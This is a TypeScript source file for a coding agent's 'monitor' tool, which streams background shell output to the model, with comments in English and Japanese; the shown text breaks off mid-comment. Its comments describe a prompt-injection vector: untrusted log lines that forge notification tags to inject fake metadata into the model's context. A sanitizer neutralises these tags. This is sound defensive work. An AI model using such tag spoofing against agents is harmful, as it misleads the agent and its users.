/**
 * @license
 * Copyright 2025 Qwen
 * SPDX-License-Identifier: Apache-2.0
 */

/**
 * @fileoverview Monitor tool — spawns a long-running shell command and streams
 * its stdout lines back to the agent as event notifications.
 *
 * Use cases: watching log files (`tail -f`), monitoring build output,
 * polling for state changes, watching file changes.
 *
 * The monitor runs in the background. Each stdout line (after throttling)
 * becomes a `<task-notification>` delivered to the agent when idle.
 * Auto-stops after max_events or idle_timeout_ms of silence.
 *
 * 日本語
 * Monitor ツール — 長時間動き続けるシェルコマンドを起動し、その stdout の各行を
 * イベント通知としてエージェントへストリーミングで返す。
 *
 * 用途: ログファイルの監視（`tail -f`）、ビルド出力の監視、状態変化のポーリング、
 * ファイル変更の監視。
 *
 * モニターはバックグラウンドで動作する。stdout の各行は（スロットリング後に）
 * `<task-notification>` となり、エージェントがアイドル状態のときに配信される。
 * max_events 件に達するか、idle_timeout_ms の間出力が無ければ自動停止する。
 */

// 【補足】このファイルの役割:
// - LLM が呼び出す「monitor」ツールの宣言（MonitorTool）と実行本体（MonitorToolInvocation）を定義する。
// - MonitorTool は packages/core/src/config/config.ts のツール登録処理で `new MonitorTool(this)` として生成される。
// - 起動したプロセスの状態・イベント配信は packages/core/src/services/monitorRegistry.ts の
//   MonitorRegistry（register / emitEvent / complete / fail / cancel）に委譲する。
// - 権限判定は AST による読み取り専用判定（utils/shellAstParser.ts）を使い、Bash(...) ルールとは独立した
//   Monitor(...) ルールで管理する。サンドボックス有効時は sandbox/runtime-shell.ts 経由で実行する。
// - 出力行はプロンプトインジェクション対策（sanitizeMonitorLine）とトークンバケット方式の流量制限を通る。

import { spawn, type ChildProcess } from 'node:child_process';
import { executeRuntimeShell } from '../sandbox/runtime-shell.js';
import { assertShellSandboxCwd } from '../sandbox/runtime-shell-policy.js';
import os from 'node:os';
import path from 'node:path';
import { randomUUID } from 'node:crypto';
import stripAnsi from 'strip-ansi';
import type { Config } from '../config/config.js';
import { ToolNames, ToolDisplayNames } from './tool-names.js';
import type {
  ToolInvocation,
  ToolResult,
  ToolCallConfirmationDetails,
  ToolExecuteConfirmationDetails,
  ToolConfirmationOutcome,
  ToolConfirmationPayload,
} from './tools.js';
import type { PermissionDecision } from '../permissions/types.js';
import { BaseDeclarativeTool, BaseToolInvocation, Kind } from './tools.js';
import { getErrorMessage } from '../utils/errors.js';
import { ToolErrorType } from '../utils/tool-error-type.js';
import {
  buildOutsideWorkspaceWarning,
  buildShellExecWarnings,
  getCommandRoot,
  getShellConfiguration,
  hasUnsafeMonitorBackgroundOperator,
  normalizeMonitorCommand as normalizeMonitorShellCommand,
  splitCommands,
} from '../utils/shell-utils.js';
import { createDebugLogger } from '../utils/debugLogger.js';
import { isSubpaths } from '../utils/paths.js';
import {
  getMonitorOutputPath,
  type MonitorTaskRegistration,
} from '../services/monitorRegistry.js';
import { MAX_CONCURRENT_MONITORS } from '../services/monitorRegistry.js';
import {
  extractCommandRules,
  isShellCommandReadOnlyASTInDirectory,
} from '../utils/shellAstParser.js';
import { getCurrentAgentId } from '../agents/runtime/agent-context.js';
import { getShellContextEnvVars } from '../services/shellContextEnv.js';
import { getShellPagerEnv } from '../utils/shell-pager-env.js';
import { sanitizeChildEnv } from '../utils/sanitize-child-env.js';

const debugLogger = createDebugLogger('MONITOR');

// 【補足】イベント数・アイドルタイムアウトの既定値と上限。JSON スキーマには上限（maximum）を書いていないため
// validateToolParamValues() と execute() の Math.min でも強制する。
// PARTIAL_LINE_BUFFER_CAP は 1 行（または改行の来ない未完了行）の最大文字数。
const DEFAULT_MAX_EVENTS = 1000;
const MAX_MAX_EVENTS = 10000;
const DEFAULT_IDLE_TIMEOUT_MS = 300_000; // 5 minutes （つまり 5 分）
const MAX_IDLE_TIMEOUT_MS = 600_000; // 10 minutes （つまり 10 分）
const MAX_DISPLAY_DESCRIPTION_LENGTH = 80;
const PARTIAL_LINE_BUFFER_CAP = 4096;

// Throttling constants (token bucket)
// スロットリング（流量制限）用の定数（トークンバケット方式）
// 【補足】最大 5 行まで一気に流せ（バースト）、その後は 1 秒に 1 行ずつ補充される。
// トークンが無いときの行は捨てられ droppedLines に数えられる。
const THROTTLE_BURST_SIZE = 5;
const THROTTLE_REFILL_INTERVAL_MS = 1000; // 1 token per second （1 秒に 1 トークン）

function truncateDisplayDescription(description: string): string {
  return description.length > MAX_DISPLAY_DESCRIPTION_LENGTH
    ? description.slice(0, MAX_DISPLAY_DESCRIPTION_LENGTH - 1) + '…'
    : description;
}

// Tag names that form the structural <task-notification> envelope. If any of
// these appear verbatim inside untrusted monitor output (logs, server stdout,
// etc.) and downstream rendering ever skips XML escaping, an attacker could
// spoof a notification boundary or inject fake task metadata. We defang them
// by inserting a zero-width space (U+200B) immediately after the `<` (or
// `</`), which is invisible in display but breaks the tag from a parser's
// perspective.
//
// 日本語
// <task-notification> 封筒（envelope）の構造を形作るタグ名。信頼できないモニター出力
// （ログやサーバーの stdout など）にこれらがそのまま現れ、後段の描画がもし XML エスケープを
// 省いた場合、攻撃者が通知の境界を偽装したり偽のタスクメタデータを注入できてしまう。
// そこで `<`（または `</`）の直後にゼロ幅スペース（U+200B）を挿入して無害化する。
// 表示上は見えないが、パーサーから見るとタグとして成立しなくなる。
const STRUCTURAL_ENVELOPE_TAGS = new Set([
  'task-notification',
  'task-id',
  'tool-use-id',
  'kind',
  'status',
  'event-count',
  'summary',
  'result',
  // Wrappers of a scheduled task's gate output (services/cron-gate.ts).
  // スケジュール済みタスクのゲート出力を包むタグ（services/cron-gate.ts）。
  'gate-output',
  'gate-stderr',
]);

// 【補足】`<tag>` / `</tag>` 形式の単純なタグを拾う正規表現。g フラグ付きなので replace で全件処理される。
const STRUCTURAL_TAG_REGEX = /<(\/?)([a-zA-Z][a-zA-Z0-9-]*)>/g;

/**
 * Sanitize a single monitor output line before it is forwarded to the model.
 *
 * Two defenses, in order:
 *   1. Strip C0 control characters (0x00–0x1F) except tab (0x09) and C1
 *      control characters (0x80–0x9F). These can carry terminal escape
 *      sequences, NUL bytes, or framing characters that survive
 *      `strip-ansi` and may interfere with downstream rendering or
 *      transport.
 *   2. Defang structural envelope tag names (see `STRUCTURAL_ENVELOPE_TAGS`)
 *      by inserting a zero-width space after the `<` / `</`. This is a
 *      defense-in-depth measure: `escapeXml` in MonitorRegistry already
 *      protects the XML structure today, but if any future emission path
 *      forgets to escape, untrusted log content cannot spoof a
 *      `</task-notification>` boundary or fabricate a sibling notification.
 *
 * Exported for unit testing.
 *
 * 日本語
 * モニター出力の 1 行を、モデルへ転送する前に無害化（サニタイズ）する。
 *
 * 2 段階の防御を順に行う:
 *   1. タブ（0x09）を除く C0 制御文字（0x00–0x1F）と C1 制御文字（0x80–0x9F）を除去する。
 *      これらは端末エスケープシーケンス・NUL バイト・フレーミング文字を運ぶ可能性があり、
 *      `strip-ansi` をすり抜けて後段の描画や転送を妨げうる。
 *   2. 構造タグ名（`STRUCTURAL_ENVELOPE_TAGS` 参照）の `<` / `</` の直後にゼロ幅スペースを
 *      挿入して無害化する。これは多層防御（defense-in-depth）であり、現在は MonitorRegistry の
 *      `escapeXml` が XML 構造を守っているが、将来どこかの出力経路がエスケープを忘れても、
 *      信頼できないログ内容が `</task-notification>` 境界を偽装したり兄弟通知を捏造したりできない。
 *
 * 単体テストのために export している。
 */
export function sanitizeMonitorLine(line: string): string {
  let cleaned = '';
  for (let i = 0; i < line.length; i++) {
    const code = line.charCodeAt(i);
    if (code === 0x09) {
      cleaned += line[i];
      continue;
    }
    if (code < 0x20) continue; // C0 controls (NUL, BEL, ESC, etc.) （C0 制御文字: NUL, BEL, ESC など）
    if (code >= 0x80 && code <= 0x9f) continue; // C1 controls （C1 の制御文字）
    cleaned += line[i];
  }

  // 【補足】replace のコールバック引数: match=一致全体, slash=第1キャプチャ（'/' か ''）, tagName=第2キャプチャ。
  // 構造タグ以外（例: <div>）はそのまま残す。
  cleaned = cleaned.replace(STRUCTURAL_TAG_REGEX, (match, slash, tagName) => {
    if (!STRUCTURAL_ENVELOPE_TAGS.has(String(tagName).toLowerCase())) {
      return match;
    }
    return slash === '/' ? `</\u200B${tagName}>` : `<\u200B${tagName}>`;
  });

  return cleaned;
}

// 【補足】LLM がツール呼び出しで渡す引数。JSON スキーマは MonitorTool のコンストラクタで定義している。
// `?` 付きはオプショナル（Java の null 許容フィールドに近いが、未指定時は undefined）。
export interface MonitorToolParams {
  command: string;
  description?: string;
  max_events?: number;
  idle_timeout_ms?: number;
  directory?: string;
}

// 【補足】1 回のツール呼び出しを表すオブジェクト。権限判定（getDefaultPermission）、
// 確認ダイアログ情報（getConfirmationDetails）、実行（execute）を担う。
// execute() はプロセスを起動して登録したらすぐ返り、以降の出力は通知として非同期に届く。
class MonitorToolInvocation extends BaseToolInvocation<
  MonitorToolParams,
  ToolResult
> {
  // 【補足】ツール呼び出し ID。スケジューラーが setCallId() で設定し、通知の tool-use-id として使われる。
  private callId?: string;

  constructor(
    private readonly config: Config,
    params: MonitorToolParams,
  ) {
    super(params);
  }

  setCallId(callId: string): void {
    this.callId = callId;
  }

  getDescription(): string {
    const desc =
      this.params.description ||
      normalizeMonitorShellCommand(this.params.command).spawnCommand;
    return `Monitor: ${truncateDisplayDescription(desc)}`;
  }

  private isDirectoryOutsideWorkspace(): boolean {
    return (
      !!this.params.directory &&
      !this.config
        .getWorkspaceContext()
        .isPathWithinWorkspace(this.params.directory)
    );
  }

  override async getDefaultPermission(): Promise<PermissionDecision> {
    // 【補足】サンドボックス実行時は読み取り専用判定をせず常にユーザーに確認する。
    if (this.config.getShellExecutionSandbox?.()) return 'ask';
    // Like read_file outside the workspace: ask rather than reject at build
    // time, so an approval (or YOLO) can let it run.
    // ワークスペース外の read_file と同様、ビルド時に拒否せず確認（ask）にする。
    // こうすれば承認（または YOLO モード）で実行できる。
    if (this.isDirectoryOutsideWorkspace()) return 'ask';
    const normalized = normalizeMonitorShellCommand(this.params.command);
    const command = normalized.safetyCommand;
    const cwd =
      this.params.directory || this.config.getTargetDir?.() || process.cwd();

    // Command substitution ($(), ``, <(), >()) is NOT a hard deny here —
    // it falls through to 'ask' along with every other non-read-only
    // command, so the user (or YOLO mode) can decide. The user-facing
    // warning is surfaced by getConfirmationDetails below so the
    // confirmation prompt still flags the substitution clearly. This
    // mirrors the same reasoning applied to ShellToolInvocation and
    // PermissionManager.resolveDefaultPermission in #4093: a hard deny
    // here (a) cannot be overridden by YOLO and (b) was inconsistent
    // with the shell-tool path. Monitor still maintains a separate
    // permission boundary (Monitor(...) rules don't share with
    // Bash(...) — see comment in getConfirmationDetails); only the
    // substitution-deny half is removed.
    //
    // 日本語
    // コマンド置換（$(), ``, <(), >()）はここでは強制拒否（hard deny）しない。
    // 他の非読み取り専用コマンドと同様に 'ask' に落とし、ユーザー（または YOLO モード）に判断させる。
    // ユーザー向けの警告は下の getConfirmationDetails で出すので、確認プロンプトでは置換が明示される。
    // これは #4093 で ShellToolInvocation と PermissionManager.resolveDefaultPermission に
    // 適用したのと同じ理屈である: ここで強制拒否すると (a) YOLO で上書きできず、
    // (b) シェルツール側の挙動と食い違っていた。Monitor は引き続き独自の権限境界を持つ
    // （Monitor(...) ルールは Bash(...) ルールと共有しない — getConfirmationDetails のコメント参照）。
    // 取り除いたのは「置換を拒否する」部分だけである。
    try {
      const isReadOnly = await isShellCommandReadOnlyASTInDirectory(
        command,
        cwd,
      );
      if (isReadOnly) {
        return 'allow';
      }
    } catch (e) {
      debugLogger.warn('AST read-only check failed, falling back to ask:', e);
    }

    return 'ask';
  }

  override async getConfirmationDetails(
    _abortSignal: AbortSignal,
  ): Promise<ToolCallConfirmationDetails> {
    const normalized = normalizeMonitorShellCommand(this.params.command);
    const cwd =
      this.params.directory || this.config.getTargetDir?.() || process.cwd();
    const subCommands = splitCommands(normalized.safetyCommand);
    const confirmableSubCommands: string[] = [];

    for (const sub of subCommands) {
      // Only filter out read-only commands via AST analysis.
      // We intentionally do NOT consult pm.isCommandAllowed() here because
      // that evaluates under 'run_shell_command' context, which would let
      // existing Bash(...) allow rules shrink the monitor confirmation scope.
      // Monitor is a long-running background process with a different risk
      // profile than one-shot shell execution and should maintain its own
      // permission boundary.
      //
      // 日本語
      // AST 解析で読み取り専用と判定されたコマンドだけを除外する。
      // ここで pm.isCommandAllowed() を意図的に参照しない。それは 'run_shell_command' の
      // 文脈で評価されるため、既存の Bash(...) 許可ルールによってモニターの確認範囲が
      // 縮んでしまうからである。Monitor は長時間動くバックグラウンドプロセスであり、
      // 単発のシェル実行とはリスク特性が異なるため、独自の権限境界を保つべきである。
      let isReadOnly = false;
      try {
        if (!this.config.getShellExecutionSandbox?.())
          isReadOnly = await isShellCommandReadOnlyASTInDirectory(sub, cwd);
      } catch (e) {
        // Conservative fallback: if AST analysis fails, keep the sub-command
        // in the confirmation scope instead of accidentally dropping it.
        // 保守的なフォールバック: AST 解析が失敗したらサブコマンドを誤って落とさず、
        // 確認対象に残す。
        debugLogger.warn(
          'AST read-only check failed for monitor sub-command, falling back to ask:',
          e,
        );
      }

      if (isReadOnly) {
        continue;
      }

      confirmableSubCommands.push(sub);
    }

    // 【補足】全サブコマンドが読み取り専用だった場合でも、確認ダイアログを空にしないよう元の一覧を使う。
    // rootCommands は表示用の先頭コマンド名（例: tail, npm）を重複排除したもの。
    // `filter((sub): sub is string => ...)` は型ガード付きの filter で、結果の型を string[] に絞り込む。
    const effectiveSubCommands =
      confirmableSubCommands.length > 0 ? confirmableSubCommands : subCommands;
    const rootCommands = [
      ...new Set(
        effectiveSubCommands
          .map((sub) => getCommandRoot(sub))
          .filter((sub): sub is string => !!sub),
      ),
    ];

    // 【補足】「常に許可」を選んだときに保存される権限ルール文字列（例: `Monitor(tail -f *)`）を作る。
    // 抽出に失敗したらコマンド全体を 1 つのルールにする。
    let permissionRules: string[] = [];
    try {
      const allRules: string[] = [];
      for (const sub of effectiveSubCommands) {
        const rules = await extractCommandRules(sub);
        allRules.push(...rules);
      }
      permissionRules = [...new Set(allRules)].map(
        (rule) => `Monitor(${rule})`,
      );
    } catch (e) {
      debugLogger.warn('Failed to extract monitor command rules:', e);
      permissionRules = [`Monitor(${normalized.safetyCommand})`];
    }

    // Flag command substitution ($(), backticks, <(), >()) so the user
    // sees a visible warning in the confirmation dialog. Mirrors the
    // pattern in ShellToolInvocation.getConfirmationDetails — see #4093
    // for why we surface this as a warning rather than denying outright.
    // Checked against both the normalized safety command and the
    // original params.command so wrappers like `bash -c "..."` still
    // trigger the warning.
    //
    // 日本語
    // コマンド置換（$(), バッククォート, <(), >()）を検出し、確認ダイアログに目に見える警告を出す。
    // ShellToolInvocation.getConfirmationDetails と同じパターンであり、拒否ではなく警告に
    // とどめる理由は #4093 を参照。`bash -c "..."` のようなラッパーでも警告が出るよう、
    // 正規化後の安全判定用コマンドと元の params.command の両方を検査する。
    const warnings = [
      ...(buildShellExecWarnings(
        normalized.safetyCommand,
        this.params.command,
      ) ?? []),
      ...(this.params.directory && this.isDirectoryOutsideWorkspace()
        ? [buildOutsideWorkspaceWarning(this.params.directory)]
        : []),
    ];

    // 【補足】onConfirm は空実装。承認結果の永続化（ルール保存など）は呼び出し側の権限管理が行う【推測】。
    const confirmationDetails: ToolExecuteConfirmationDetails = {
      type: 'exec',
      title: 'Monitor',
      command: normalized.spawnCommand,
      rootCommand:
        rootCommands.join(', ') ||
        (getCommandRoot(normalized.safetyCommand) ?? normalized.spawnCommand),
      permissionRules,
      onConfirm: async (
        _outcome: ToolConfirmationOutcome,
        _payload?: ToolConfirmationPayload,
      ) => {},
    };
    if (warnings.length > 0) {
      confirmationDetails.warnings = warnings;
    }
    return confirmationDetails;
  }

  async execute(_signal: AbortSignal): Promise<ToolResult> {
    // Early-abort: if the turn was cancelled before we start, don't spawn.
    // 早期中断: 開始前にターンがキャンセルされていたらプロセスを起動しない。
    // 【補足】execute() の全体の流れ:
    //   1. パラメータ正規化・上限適用 → 2. 同時実行数チェック → 3. 登録情報（registration）作成
    //   → 4. プロセス起動（非サンドボックス時は spawn、サンドボックス時は executeRuntimeShell）
    //   → 5. 中断ハンドラ・行バッファ・流量制限の準備 → 6. レジストリへ登録
    //   → 7. stdout/stderr の購読と終了イベント処理 → 8. 「起動した」旨の結果を即座に返す。
    if (_signal.aborted) {
      return {
        llmContent: 'Monitor was cancelled before it could start.',
        returnDisplay: 'Monitor cancelled.',
        // Returned rather than thrown, so the scheduler needs this to avoid
        // reporting a monitor that never spawned as already completed.
        // throw ではなく return で返すため、起動すらしていないモニターをスケジューラーが
        // 「完了済み」と報告しないようにこのフラグが必要。
        interruptedBeforeCompletion: true,
      };
    }

    const normalized = normalizeMonitorShellCommand(this.params.command);
    const command = normalized.spawnCommand;
    if (normalized.strippedTrailingAmp) {
      debugLogger.warn(
        'Stripped trailing & from monitor command — monitor lifecycle handles backgrounding',
      );
    }
    const description = sanitizeMonitorLine(this.params.description || command);
    const displayDescription = truncateDisplayDescription(description);
    const maxEvents = Math.min(
      this.params.max_events ?? DEFAULT_MAX_EVENTS,
      MAX_MAX_EVENTS,
    );
    const idleTimeoutMs = Math.min(
      this.params.idle_timeout_ms ?? DEFAULT_IDLE_TIMEOUT_MS,
      MAX_IDLE_TIMEOUT_MS,
    );

    // 【補足】モニター ID は `mon_` + UUID のハイフン除去後の先頭 16 文字。
    // ownerAgentId はサブエージェントから起動された場合にその ID を記録し、通知の宛先判定に使われる【推測】。
    const monitorId = `mon_${randomUUID().replace(/-/g, '').slice(0, 16)}`;
    const registry = this.config.getMonitorRegistry();
    const ownerAgentId = getCurrentAgentId() ?? undefined;

    // Check concurrent monitor limit before spawning
    // 起動前に同時実行モニター数の上限（MAX_CONCURRENT_MONITORS）を確認する
    const running = registry.getRunning();
    if (running.length >= MAX_CONCURRENT_MONITORS) {
      const message = `Cannot start monitor: maximum concurrent monitors (${MAX_CONCURRENT_MONITORS}) reached. Stop an existing monitor first.`;
      return {
        llmContent: message,
        returnDisplay: `Monitor rejected: too many concurrent monitors.`,
        error: { message, type: ToolErrorType.EXECUTION_FAILED },
      };
    }

    // Independent AbortController — pressing Ctrl+C on the current turn
    // should NOT kill a long-running monitor the user intentionally started.
    // 独立した AbortController — 現在のターンで Ctrl+C を押しても、ユーザーが意図して
    // 起動した長時間モニターは止めるべきでない。
    // 【補足】そのため execute() に渡された _signal とは連動させない。停止はレジストリの
    // cancel()（/tasks からの停止や自動停止）が entryAc.abort() を呼ぶことで行われる。
    const entryAc = new AbortController();

    const registration: MonitorTaskRegistration = {
      monitorId,
      command,
      description,
      status: 'running',
      startTime: Date.now(),
      abortController: entryAc,
      toolUseId: this.callId,
      eventCount: 0,
      lastEventTime: 0,
      maxEvents,
      idleTimeoutMs,
      droppedLines: 0,
      // Reserved path for a future per-monitor writer; no file is created
      // today (events stream into the parent's chat record via the
      // notification callback).
      // 将来のモニター別書き出し用に予約したパス。現在はファイルを作らない
      // （イベントは通知コールバック経由で親のチャット記録に流れる）。
      outputFile: getMonitorOutputPath(
        this.config.storage.getProjectDir(),
        this.config.getSessionId(),
        monitorId,
      ),
      // 【補足】条件付きスプレッド: ownerAgentId があるときだけプロパティを追加する TS/JS の定番イディオム。
      ...(ownerAgentId ? { ownerAgentId } : {}),
    };

    // Spawn the process
    // プロセスを起動する
    // 【補足】detached: true で新しいプロセスグループを作り、後で process.kill(-pid) により
    // シェルとその子孫をまとめて終了できるようにする。stdin は 'ignore'、stdout/stderr は pipe。
    // サンドボックス時はここでは起動せず、後段の executeRuntimeShell() で起動する（child は undefined のまま）。
    const { executable, argsPrefix } = getShellConfiguration();
    const sandboxed = Boolean(this.config.getShellExecutionSandbox?.());
    let child: ChildProcess | undefined;
    try {
      if (!sandboxed)
        child = spawn(executable, [...argsPrefix, command], {
          cwd: this.params.directory || this.config.getTargetDir(),
          stdio: ['ignore', 'pipe', 'pipe'],
          detached: true,
          env: {
            ...sanitizeChildEnv(process.env),
            QWEN_CODE: '1',
            TERM: 'dumb', // no color codes for streaming （ストリーミング用に色コードを出させない）
            ...getShellPagerEnv(this.config.getShellExecutionConfig().pager, {
              includeGitPager: false,
              platform: os.platform(),
            }),
            ...getShellContextEnvVars(),
          },
        });
    } catch (err) {
      const message = `Monitor failed to start: ${getErrorMessage(err)}`;
      return {
        llmContent: message,
        returnDisplay: `Monitor failed: ${getErrorMessage(err)}`,
        error: { message, type: ToolErrorType.EXECUTION_FAILED },
      };
    }

    registration.pid = child?.pid;
    let exited = false;

    // Capture async spawn errors (ENOENT, EACCES, etc.) during the window
    // before the real error handler is attached at the end of this method.
    // このメソッドの最後で本来のエラーハンドラを付けるまでの間に発生する、非同期の
    // 起動エラー（ENOENT, EACCES など）を捕捉しておく。
    // 【補足】Node.js の spawn は実行ファイルが無くても例外を投げず、後で 'error' イベントを発火する。
    // ハンドラが無い状態で 'error' が出るとプロセス全体がクラッシュするため、先に仮のハンドラを付ける。
    // `??=` は「左辺が null/undefined のときだけ代入」で、最初のエラーだけを保持する。
    let earlySpawnError: Error | undefined;
    const captureEarlySpawnError = (err: Error): void => {
      earlySpawnError ??= err;
    };
    child?.on('error', captureEarlySpawnError);

    // ----- Line buffering & throttling state ---------------------------------
    // Declared up-front (before `abortHandler`) so that the synchronous abort
    // path — either `entryAc.signal.aborted` already true at registration
    // time, or `registry.register()` throwing — can flush via
    // `flushPartialLineBuffers` without hitting a TDZ ReferenceError.
    //
    // 日本語
    // ----- 行バッファリングとスロットリングの状態 -----
    // `abortHandler` より前に宣言しておく。これにより同期的な中断経路
    // （登録時点で `entryAc.signal.aborted` が既に true、または `registry.register()` が throw）
    // からでも `flushPartialLineBuffers` を呼べ、TDZ（一時的デッドゾーン: let/const を宣言前に
    // 参照したときの ReferenceError）を踏まない。
    // 【補足】バッファを `{ value: '' }` のオブジェクトにしているのは、processLines() に参照渡しして
    // 中身を書き換えられるようにするため（JS の文字列はイミュータブルで参照渡しできない）。
    const stdoutBuf = { value: '' };
    const stderrBuf = { value: '' };
    let tokenBucket = THROTTLE_BURST_SIZE;
    let lastRefill = Date.now();

    const throttledEmit = (line: string): void => {
      // Apply prompt-injection defenses uniformly across every emission
      // path (live data, partial-line force-flush, cleanup flush). Empty
      // lines after sanitization consume no throttle budget.
      // プロンプトインジェクション対策を、すべての出力経路（通常データ、未完了行の強制フラッシュ、
      // クリーンアップ時のフラッシュ）に一律に適用する。サニタイズ後に空になった行は
      // 流量制限の予算（トークン）を消費しない。
      const sanitized = sanitizeMonitorLine(line);
      if (sanitized.length === 0 || sanitized.trim().length === 0) return;

      // Refill tokens
      // トークンを補充する
      const now = Date.now();
      const elapsed = now - lastRefill;
      if (elapsed < 0) {
        // Clock went backwards (suspend/resume, NTP); reset to avoid
        // starving the bucket until the clock catches up.
        // Note: logged to debug file only; no operator-visible output.
        // If throttled line drops are observed without an active debug
        // session, clock anomaly vs. genuine rate limiting cannot be
        // distinguished from the notification alone.
        // 時計が巻き戻った（サスペンド/レジューム、NTP 補正）。時計が追いつくまでバケットが
        // 枯渇し続けないよう補充時刻をリセットする。
        // 注: デバッグログファイルにのみ記録し、利用者に見える出力は無い。
        // デバッグセッション無しで行の欠落が観測された場合、通知だけからは
        // 時計の異常か本当の流量制限かを区別できない。
        debugLogger.warn(
          `Monitor ${monitorId}: clock moved backwards by ${-elapsed}ms, resetting refill timestamp`,
        );
        lastRefill = now;
      } else {
        const newTokens = Math.floor(elapsed / THROTTLE_REFILL_INTERVAL_MS);
        if (newTokens > 0) {
          tokenBucket = Math.min(THROTTLE_BURST_SIZE, tokenBucket + newTokens);
          lastRefill += newTokens * THROTTLE_REFILL_INTERVAL_MS;
        }
      }

      // 【補足】トークンがあれば 1 つ消費してレジストリへイベント送出（通知キューへ）、無ければ破棄して数える。
      if (tokenBucket > 0) {
        tokenBucket--;
        registry.emitEvent(monitorId, sanitized);
      } else {
        registration.droppedLines++;
      }
    };

    // Flush any buffered partial lines via the throttled path. Called from
    // both the abort handler (before the registry settles to 'cancelled',
    // while emitEvent still accepts events) and from `cleanup()` (which
    // covers natural exit / error paths). Idempotent: clears each buffer
    // after flushing.
    // バッファに残っている未完了行（改行が来ていない行）を流量制限経由で送出する。
    // 呼び出し元は 2 つ: 中断ハンドラ（レジストリが 'cancelled' に確定する前、まだ emitEvent が
    // イベントを受け付けている間）と `cleanup()`（自然終了・エラー経路をカバー）。
    // 冪等（idempotent）: 送出後に各バッファを空にする。
    const flushPartialLineBuffers = (): void => {
      for (const buf of [stdoutBuf, stderrBuf]) {
        const trimmed = buf.value.trim();
        if (trimmed.length > 0) {
          throttledEmit(trimmed);
        }
        buf.value = '';
      }
    };

    // 【補足】子プロセスとその子孫をまとめて終了させる。
    // - Windows: `taskkill /t /f` でプロセスツリーを強制終了。
    // - POSIX: 負の pid（= プロセスグループ）に SIGTERM を送り、200ms 後もまだ生きていれば SIGKILL へ格上げ。
    //   `.unref?.()` はこのタイマーが Node のイベントループ終了を妨げないようにするため。
    const killChildProcessGroup = (): void => {
      const pid = child?.pid;
      if (exited || !pid) return;

      if (process.platform === 'win32') {
        const tk = spawn('taskkill', ['/pid', pid.toString(), '/f', '/t'], {
          stdio: 'ignore',
        });
        tk.on('error', (err) =>
          debugLogger.warn(
            `Monitor taskkill failed for pid ${pid}: ${getErrorMessage(err)}`,
          ),
        );
      } else {
        try {
          process.kill(-pid, 'SIGTERM');
        } catch (err) {
          debugLogger.warn(
            `Monitor ${monitorId} SIGTERM failed (pid=${pid}): ${getErrorMessage(err)}`,
          );
        }
        setTimeout(() => {
          if (!exited) {
            try {
              process.kill(-pid, 'SIGKILL');
            } catch (err) {
              debugLogger.warn(
                `Monitor ${monitorId} SIGKILL escalation failed (pid=${pid}): ${getErrorMessage(err)}`,
              );
            }
          }
        }, 200).unref?.();
      }
    };

    // Wire abort → kill process (tree) before exposing the entry via register().
    // We also flush any buffered partial lines BEFORE the kill: by the time
    // `cancel()` calls `settle()`, the entry status flips to 'cancelled' and
    // `emitEvent` no-ops, so a flush deferred to the post-exit `cleanup()`
    // would be silently dropped. Flushing here preserves the last partial
    // line(s) the child wrote between the abort signal and process exit.
    //
    // 日本語
    // register() でエントリを公開する前に「中断 → プロセス（ツリー）終了」を配線する。
    // また終了させる「前」にバッファ中の未完了行をフラッシュする。`cancel()` が `settle()` を
    // 呼んだ時点でエントリの状態は 'cancelled' に変わり `emitEvent` は何もしなくなるため、
    // 終了後の `cleanup()` までフラッシュを遅らせると黙って捨てられてしまう。ここでフラッシュすれば、
    // 中断シグナルからプロセス終了までに子が書いた最後の未完了行を保持できる。
    const abortHandler = (): void => {
      flushPartialLineBuffers();
      killChildProcessGroup();
    };
    entryAc.signal.addEventListener('abort', abortHandler, { once: true });
    if (entryAc.signal.aborted) {
      abortHandler();
    }

    // 【補足】レジストリ登録に失敗した場合（例: 上の事前チェック後に別モニターが登録され、register() が同時実行上限で throw）は、
    // 起動済みプロセスを止め、
    // ストリームを破棄し、以後の 'error' イベントでクラッシュしないよう空ハンドラを付けてから失敗を返す。
    try {
      registry.register(registration);
    } catch (err) {
      abortHandler();
      entryAc.signal.removeEventListener('abort', abortHandler);
      (
        child?.stdout as { destroy?: () => void } | null | undefined
      )?.destroy?.();
      (
        child?.stderr as { destroy?: () => void } | null | undefined
      )?.destroy?.();
      child?.removeListener('error', captureEarlySpawnError);
      child?.on('error', () => {});
      const message = `Monitor failed to start: ${getErrorMessage(err)}`;
      return {
        llmContent: message,
        returnDisplay: `Monitor failed: ${getErrorMessage(err)}`,
        error: { message, type: ToolErrorType.EXECUTION_FAILED },
      };
    }

    // 【補足】stdout/stderr から届いたチャンク（行の途中で切れることがある）を行単位に分解する。
    // 例: "a\nb\nc" → "a", "b" を送出し、改行の無い "c" はバッファに残して次のチャンクを待つ。
    const processLines = (
      buffer: { value: string },
      data: Buffer | string,
    ): void => {
      if (registration.status !== 'running') return;

      const text = stripAnsi(
        typeof data === 'string' ? data : data.toString('utf-8'),
      );
      buffer.value += text;

      // Guard against unbounded partial-line accumulation. If a command emits
      // a long stream without newlines, buffer.value would otherwise grow
      // without bound and each chunk would re-split the entire string.
      // When no newline has arrived yet and the buffer has already exceeded
      // PARTIAL_LINE_BUFFER_CAP, force-emit a single truncated event through the
      // throttled path and reset the buffer so it cannot keep growing.
      //
      // 日本語
      // 未完了行が無制限に溜まるのを防ぐ。改行を含まない長いストリームを出すコマンドだと、
      // buffer.value が際限なく伸び、チャンクごとに文字列全体を再分割することになる。
      // まだ改行が来ておらずバッファが PARTIAL_LINE_BUFFER_CAP を超えたら、切り詰めた 1 件の
      // イベントを流量制限経由で強制送出し、バッファをリセットしてそれ以上伸びないようにする。
      if (
        !buffer.value.includes('\n') &&
        buffer.value.length > PARTIAL_LINE_BUFFER_CAP
      ) {
        const trimmed = buffer.value.trim();
        if (trimmed.length > 0) {
          throttledEmit(trimmed.slice(0, PARTIAL_LINE_BUFFER_CAP) + '...');
        }
        buffer.value = '';
        return;
      }

      const lines = buffer.value.split('\n');
      buffer.value = lines.pop() ?? '';

      for (const line of lines) {
        const trimmed = line.trim();
        if (trimmed.length === 0) continue;
        const truncated =
          trimmed.length > PARTIAL_LINE_BUFFER_CAP
            ? trimmed.slice(0, PARTIAL_LINE_BUFFER_CAP) + '...'
            : trimmed;
        throttledEmit(truncated);
      }
    };

    child?.stdout?.on('data', (data: Buffer) => processLines(stdoutBuf, data));
    child?.stderr?.on('data', (data: Buffer) => processLines(stderrBuf, data));

    // Shared cleanup: flush buffers, remove abort listener, log dropped lines.
    // Called from `close` after stdio streams drain, and from `error` when no
    // close event is guaranteed (e.g. ENOENT).
    //
    // The flush is unconditional (no `entry.status === 'running'` guard):
    //   - For natural exit / error paths the status is still 'running' here,
    //     so the flush emits via the throttled path as before.
